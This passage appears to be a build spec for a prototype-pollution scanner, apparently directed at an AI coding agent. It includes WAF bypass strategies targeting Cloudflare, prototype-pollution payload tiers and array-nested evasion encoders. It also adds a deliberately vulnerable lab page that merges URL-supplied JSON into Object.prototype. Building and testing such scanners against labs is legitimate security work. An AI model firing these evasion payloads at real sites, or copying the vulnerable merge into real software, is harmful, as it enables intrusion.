         → Unit test: cloudflare profile → MULTI-01 ranked first
         → Unit test: strategies filtered correctly when multipart not accepted

Step 6:  Build bypass_validator.py
         → Unit test: block detection from mock 403 + Ray ID body
         → Unit test: bypass confirmation from mock 200 matching baseline

Step 7:  Build waf_bypass_engine.py — full orchestrator
         → integration test against /waf_sim route
         → MANDATORY: bypass_found=True against Lab WAF simulation

Step 8:  Integrate into sspp_detector.py and gadget_confirmer.py
         → Run existing integration tests — they must still pass
         → If SSPP detection now routes through bypass engine, json_spaces
           test must still confirm SSPP (via bypass if needed)

Step 9:  Run full test suite:
         pytest tests/ integration_tests/ -v --asyncio-mode=auto → 0 failures

Step 10: Final CLI test against Lab with WAF sim active:
         python -m pphunter http://127.0.0.1:{LAB_PORT} --modules all
         Verify: WAF detected in profile output, bypass strategy shown in report,
         SSPP still confirmed despite WAF simulation
```

---

## WHAT DONE LOOKS LIKE

WAF bypass engine is complete when:

1. `pytest tests/ integration_tests/ -v` → 0 failures
2. `test_bypass_engine_against_lab_waf_sim` → `bypass_found=True`, strategy identified
3. All 12 structural mutations pass payload preservation tests
4. WAF fingerprinting correctly identifies Cloudflare from `cf-ray` header
5. CLI run against Lab with WAF sim shows bypass strategy in report output:
   ```
   [✓] WAF detected        Cloudflare (high confidence)
   [✓] Bypass found        MULTI-01 — boundary continuation
   [✓] SSPP confirmed      json_spaces via bypass strategy
   ```
6. `waf_encoder.py` (old 6 encoders) still available as `--fallback-encoders` flag

---

## CONSTRAINTS

- `structural_mutator.py` is pure functions only — no network calls, no side effects
- All mutations must preserve the attack payload content exactly — never modify the payload
- Block detection uses response analysis only — never sends additional probe requests
- `max_attempts` hard limit of 6 strategies per endpoint — prevents hammering
- 0.5-1.0 second delay between bypass attempts — enforced, not optional
- Gzip strategy only attempted if `Content-Encoding: gzip` is accepted
  (check via Accept-Encoding in baseline response)
- Cookie strategy only attempted if endpoint uses cookie-based auth
- All bypass attempts are logged in the report with their strategy_id
- The engine degrades gracefully: if all strategies blocked, return `bypass_found=False`
  and continue with the rest of the scan — never halt the pipeline
PPHunter — Array.prototype Pollution Vector
Add this as a new payload tier and detection module to the existing codebase.
What it is:
Most PP sanitizers and WAF rules block __proto__ and check for Object.prototype pollution. They often do not check Array.prototype. Since arrays in JavaScript also inherit from Object.prototype through the prototype chain, polluting Array.prototype can reach the same sinks if the application iterates over arrays using for...in loops or uses array spread operations that walk the prototype chain.
Where to add it:
In cspp_detector.py, extend PAYLOAD_TIERS with a new tier:
python"tier5_array_prototype": [
    # Direct Array.prototype pollution
    "__proto__[pphunter_test]=1",           # via array instance
    "constructor[prototype][pphunter_test]=1",
    # Array-specific paths
    "[]=pphunter_test",
    "0[__proto__][pphunter_test]=1",
    # JSON body variants
    '{"__proto__": {"pphunter_test": 1}, "arr": []}',
    # Array constructor path
    '{"arr": {"constructor": {"prototype": {"pphunter_test": 1}}}}',
]
In waf_encoder.py, add a 7th encoder:
pythondef array_prototype_encoder(payload: dict) -> EncodedPayload:
    """
    Reframes the payload as targeting Array.prototype instead of Object.prototype.
    WAFs blocking __proto__ on Object often miss Array instance paths.
    Technique: set property on array instance's __proto__, which IS Array.prototype,
    which inherits from Object.prototype — same pollution, different entry point.
    """
    # Convert {"__proto__": {"x": 1}} to array-path equivalent
    raw = json.dumps(payload)
    # Wrap in array context that WAFs may not inspect
    array_wrapped = f'{{"items": [], "__proto__": {json.dumps(payload.get("__proto__", {}))}}}'
    return EncodedPayload(
        strategy="array_prototype",
        content_type="application/json",
        body=array_wrapped,
        extra_headers={},
        description="Array.prototype path — bypasses sanitizers checking only Object keywords"
    )
In structural_mutator.py, add Strategy 13:
pythondef array_prototype_path(payload: dict) -> MutatedRequest:
    """
    WAFFLED-adjacent: send payload nested inside an array structure.
    WAF JSON rules often apply to top-level object keys only.
    Array-nested __proto__ reaches the same sink if the backend
    iterates or merges recursively.
    """
    inner = payload.get("__proto__", {})
    wrapped = json.dumps({
        "data": [{"__proto__": inner}],
        "meta": {}
    })
    return MutatedRequest(
        strategy_id="ARRAY-01",
        strategy_name="array_prototype_path",
        headers={"Content-Type": "application/json"},
        body=wrapped.encode(),
        bypass_category="array_structural",
        waf_target="generic",
        framework_target="express,flask",
        description="Array-nested __proto__ — WAF top-level rules miss nested array context"
    )
Add to Lab for testing:
In lab/static/index.html, add a vulnerable pattern that processes arrays:
javascript// Array-based vulnerable merge — processes array items recursively
function mergeConfig(items) {
    items.forEach(function(item) {
        // Vulnerable: no key sanitization on array item properties
        Object.keys(item).forEach(function(key) {
            if (typeof item[key] === 'object') {
                Object.assign(Object.prototype, item[key]);
            }
        });
    });
}

// Called with user-controlled data from URL
const params = new URLSearchParams(location.search);
if (params.get('config')) {
    try {
        mergeConfig(JSON.parse(params.get('config')));
    } catch(e) {}
}
Test:
pythonasync def test_array_prototype_cspp(lab_server):
    """
    Confirm Array.prototype path pollutes Object.prototype
    via the array-merge pattern in index.html
    """
    target = f"http://127.0.0.1:{lab_server.port}"
    payload_url = (
        f"{target}/?config="
        + quote('[{"__proto__":{"pphunter_test":"1"}}]')
    )
    async with async_playwright() as p:
        browser = await p.chromium.launch(headless=True)
        page = await browser.new_page()
        baseline = await page.evaluate(
            "() => Object.getOwnPropertyNames(Object.prototype)"
        )
        await page.goto(payload_url)
        await page.wait_for_load_state("networkidle")
        post = await page.evaluate(
            "() => Object.prototype.hasOwnProperty('pphunter_test')"
        )
        await browser.close()

    assert post == True, "Array.prototype path did not pollute Object.prototype"
What this adds to the WAF bypass profile:
Most WAF rules for prototype pollution are written as string matches against __proto__ appearing as a top-level JSON key or URL parameter. An __proto__ key nested inside an array element at data[0].__proto__ has a different structural path that many rule sets do not cover. This is not a guaranteed bypass against every WAF but it is a meaningful additional probe that costs one extra request and covers a real gap.

Begin with Step 1.
